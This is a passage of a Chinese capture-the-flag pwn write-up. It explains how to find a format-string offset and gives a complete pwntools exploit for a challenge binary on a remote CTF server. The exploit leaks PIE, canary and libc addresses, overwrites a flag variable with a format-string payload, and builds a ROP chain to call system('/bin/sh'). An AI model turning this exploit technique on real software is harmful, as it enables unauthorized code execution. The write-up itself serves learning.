> 终于到下一步了，这一步更加让人摸不着头脑。为什么一定要12？我们这里做一下解释：**如果我要修改flag_addr，要先把它放在栈上，然后让%n指向它所在的偏移**，flag_addr这个地址本身需要被放在栈上，%n才能找到它，12表示flag_addr是栈上的第12个参数。为什么要这么做呢，payload = fmtstr_payload(12, {flag_addr: 0x1234})首先这行代码是要让flag变量的值等于这个值，但是我们需要知道我们输入进去的内容（也就是aaaa什么什么的）在栈上的哪个位置（这个栈是printf函数执行时自己创建的栈）也就是参数位置。所以我们需要确定，于是可以用AAAA%n$p来看输出从而确定偏移值。我们可以利用这行代码进行确定：
>
> ```python
> from pwn import *
> for i in range(1, 20):
>     print(i)
>     p = process('./pwn')
>     payload = f'AAAA%{i}$p'
>     p.sendlineafter(b'name: ', payload.encode())
>     p.sendlineafter(b'choice: ', b'1')
>     res = p.recvuntil(b'Menu:')
>     print(res)
>     p.close()
> ```
>
> 可以看到在第12项的时候输出为：b'hello, AAAA0x2432312541414141\nMenu:，这便证明了偏移为12

然后我们要填充构建最后的payload以实现栈溢出并执行system('/bin/sh')了

#### 最终payload构建过程：

先填充到canary之前，这里的0x68是通过看对应的栈溢出点(bye函数的read函数)，由于我们是需要通过read读取输入，然后栈溢出的，所以对应的栈是read的栈（之所以能调用read函数是因为之前的flag以及被修改了，所以可以保证程序不被退出）然后，看到**__readfsqword(0x28u)**，这个return是通过比较两者相同（结果为0），v2是函数开头保存的canary副本，则没有溢出，函数正常返回，若canary被破坏，则会触发栈保护错误（这是编译器自动插入的栈保护代码）
**Canary**是栈保护机制中放在栈上return address之前的一个随机值，用于检测栈溢出。

**0x68计算过程：**查看buf（输入存储变量的位置）与 canary副本的距离（通过rbp或者rsp的相对距离来计算）

然后canary不能被修改，所以保持原值不变

这里为什么覆盖完canary就可以覆盖rbp指针了，可以结合IDA来看，canary副本（v2）的地址是rbp-8h，而**Canary是8字节整数**，所以填充完canary后就是rbp指针了。

既然rbp都被覆盖了，就该开始构造payload了，第一条是pop rdi; ret，asm是生成该指令的机器码，libc.search是在libc的内存中搜索该机器码，next是取第一个找到的地址，然后加上libc基址得到运行时地址。executable=True是搜索有可执行权限的代码段。<font size=4 color=yellow>其实这里在无NX（代码段不可写）的情况下也可以不用libc中的这条指令，直接得到运行时写入地址然后让程序执行该地址的代码。只是ROP利用的已有代码片段，即gadget来构建payload的。这样写更复杂（因为有NX，所以写不了shellcode）</font>

**\x00**是字符串的终止符(null byte)，C语言中字符串以\0结尾，/bin/sh作为C字符串传递给`system`时，需要null结尾，所以搜索内存中的/bin/sh\x00才能匹配到完整的字符串。

后面的ret命令（等同于pop rip，从栈上弹出一个值给指令指针rip，然后rsp+8）是为了满足system的对齐要求。**在system V AMD64 ABI调用约定中，call指令执行前，栈指针rsp必须满足rsp % 16 == 8（即16字节对齐再减8，因为call会压入8字节返回地址，使对齐变为rsp%16==0 进入函数）如果进入system时rsp%16！=0可能会因SSE指令或某些检查导致段错误。加一个ret gadget会让rsp额外减8，从而调整对齐状态。**

然后再加上system的地址，于是整条payload构建成功！

然后执行栈溢出就大功告成了

```python
from pwn import *

context(arch='amd64', os='linux')

# p = process('./pwn')
p = remote('challenge.ilovectf.cn', 30078)
libc = ELF('./libc.so.6')

payload = b'aaaa%9$paaaa%25$paaaa%27$p'

p.sendlineafter(b'name: ', payload)
p.sendlineafter(b'choice: ', b'1')
p.recvuntil(b'aaaa')

pie_leak = int(p.recv(14), 16)
pie_base = pie_leak-0x12f7

flag_addr = pie_base + 0x4010

p.recvuntil(b'aaaa')
canary = int(p.recv(18), 16)

p.recvuntil(b'aaaa')
libc_leak = int(p.recv(14), 16)
libc_base = libc_leak - 0x21c87

info('PIE: '+hex(pie_base))
info('Canary: '+hex(canary))
info('libc: '+hex(libc_base))

payload = fmtstr_payload(12, {flag_addr: 0x1234})

p.sendlineafter(b'choice: ', b'2')
p.sendlineafter(b'name: ', payload)
p.sendlineafter(b'choice: ', b'1')
info('flag: '+str(p.recvuntil(b'bye')))

payload = b'a' * 0x68
payload += p64(canary)
payload += b'a' * 8

pop = libc_base + next(libc.search(asm('pop rdi;ret'), executable=True))
payload += p64(pop)

sh = libc_base + next(libc.search(b'/bin/sh\x00'))
payload += p64(sh)

dq = libc_base + next(libc.search(asm('ret;'), executable=True))
payload += p64(dq)

system = libc_base + libc.sym['system']
payload += p64(system)

p.sendlineafter(b'choice: ', b'3')
p.sendline(payload)

p.interactive()
```

#### 这里再插个小知识点，我发现本地到最后会EOF，这是因为本地process用的是本地的libc，所以和靶机环境不一样，可以用这个

```
p = process(['./ld-2.23.so', './pwn'], env={'LD_PRELOAD':'./libc.so.6'})
```

至此，此题完！！！！！！！！！

---

---

---



